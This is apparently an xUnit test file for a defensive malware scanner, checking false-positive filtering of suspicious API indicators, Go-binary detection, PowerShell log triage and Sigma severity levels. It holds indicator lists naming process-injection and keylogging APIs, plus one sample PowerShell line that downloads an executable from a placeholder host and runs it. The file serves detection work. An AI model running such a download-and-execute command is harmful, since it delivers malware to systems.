using System.Collections.Generic;
using KovertShield.Core;
using KovertShield.Core.Scanning;
using KovertShield.Core.Scanning.Modules;
using KovertShield.Core.Security;
using Xunit;

namespace KovertShield.Tests;

public class FalsePositiveTests
{
    private static Dictionary<IndicatorGroup, List<string>> Hits() => new()
    {
        [IndicatorGroup.Injection] = new() { "WriteProcessMemory", "CreateRemoteThread", "SetThreadContext", "VirtualAllocEx" },
        [IndicatorGroup.Keyboard] = new() { "GetAsyncKeyState", "keylog" },
        [IndicatorGroup.Download] = new() { "URLDownloadToFile" },
    };

    private static HashSet<string> Imports(params string[] s) => new(s, StringComparer.OrdinalIgnoreCase);

    [Fact]
    public void Go_programs_only_count_apis_they_import()
    {
        // dockerd, GitHub's runner agent… carry golang.org/x/sys/windows' API names as strings
        var r = FileAnalyzer.FilterApiIndicators(Hits(), Imports("LoadLibraryW", "GetProcAddress", "WriteFile"), goProgram: true);
        Assert.False(r.ContainsKey(IndicatorGroup.Injection));
        Assert.Equal("keylog", Assert.Single(r[IndicatorGroup.Keyboard]));
        Assert.True(r.ContainsKey(IndicatorGroup.Download)); // other groups untouched
    }

    [Fact]
    public void Imported_apis_still_count()
    {
        var r = FileAnalyzer.FilterApiIndicators(Hits(), Imports("WriteProcessMemory", "CreateRemoteThread", "VirtualAllocEx", "ExitProcess"), goProgram: false);
        Assert.Equal(3, r[IndicatorGroup.Injection].Count);
    }

    [Fact]
    public void Programs_resolving_apis_by_name_keep_string_hits()
    {
        var r = FileAnalyzer.FilterApiIndicators(Hits(), Imports("GetProcAddress", "LoadLibraryA"), goProgram: false);
        Assert.Equal(4, r[IndicatorGroup.Injection].Count);
    }

    [Fact]
    public void No_import_table_keeps_everything()
    {
        var r = FileAnalyzer.FilterApiIndicators(Hits(), Imports(), goProgram: true);
        Assert.Equal(4, r[IndicatorGroup.Injection].Count);
    }

    [Fact]
    public void Go_build_id_is_recognised() =>
        Assert.True(FileAnalyzer.IsGoProgram(System.Text.Encoding.ASCII.GetBytes("xx\xff Go build ID: \"abc/def\" yy")));

    [Fact]
    public void Windows_module_text_in_powershell_logs_is_ignored()
    {
        var manifest = new Dictionary<string, string?> { ["ScriptBlockText"] = "@{\nGUID = \"1DA87E53\"\nModuleVersion = \"7.0.0.0\"\nCmdletsToExport = @('Invoke-WebRequest')\n}" };
        var cdxml = new Dictionary<string, string?> { ["ScriptBlockText"] = "if ($__cmdletization_objectModelWrapper -is [System.Management.Automation.IDynamicParameters]) {}" };
        var attack = new Dictionary<string, string?> { ["ScriptBlockText"] = "Invoke-WebRequest http://x/a.exe -OutFile $env:TEMP\\a.exe; Start-Process $env:TEMP\\a.exe" };
        Assert.True(EventLogHunt.IsWindowsModuleScript(manifest));
        Assert.True(EventLogHunt.IsWindowsModuleScript(cdxml));
        Assert.False(EventLogHunt.IsWindowsModuleScript(attack));
    }

    [Fact]
    public void Medium_sigma_rules_are_information_unless_they_point_at_user_folders()
    {
        Assert.Equal(Severity.Info, EventLogHunt.SeverityOf(1, @"C:\Windows\System32\sshd.exe").Item1);
        Assert.Equal(Severity.Low, EventLogHunt.SeverityOf(1, @"C:\Users\bob\AppData\Local\Temp\x.exe").Item1);
        Assert.Equal(Severity.Medium, EventLogHunt.SeverityOf(2, null).Item1);
        Assert.Equal(Severity.High, EventLogHunt.SeverityOf(3, null).Item1);
    }

    [Fact]
    public void Managed_assemblies_are_not_side_loaded_dlls() =>
        Assert.True(MemoryModule.IsManagedAssembly(typeof(FalsePositiveTests).Assembly.Location));
}
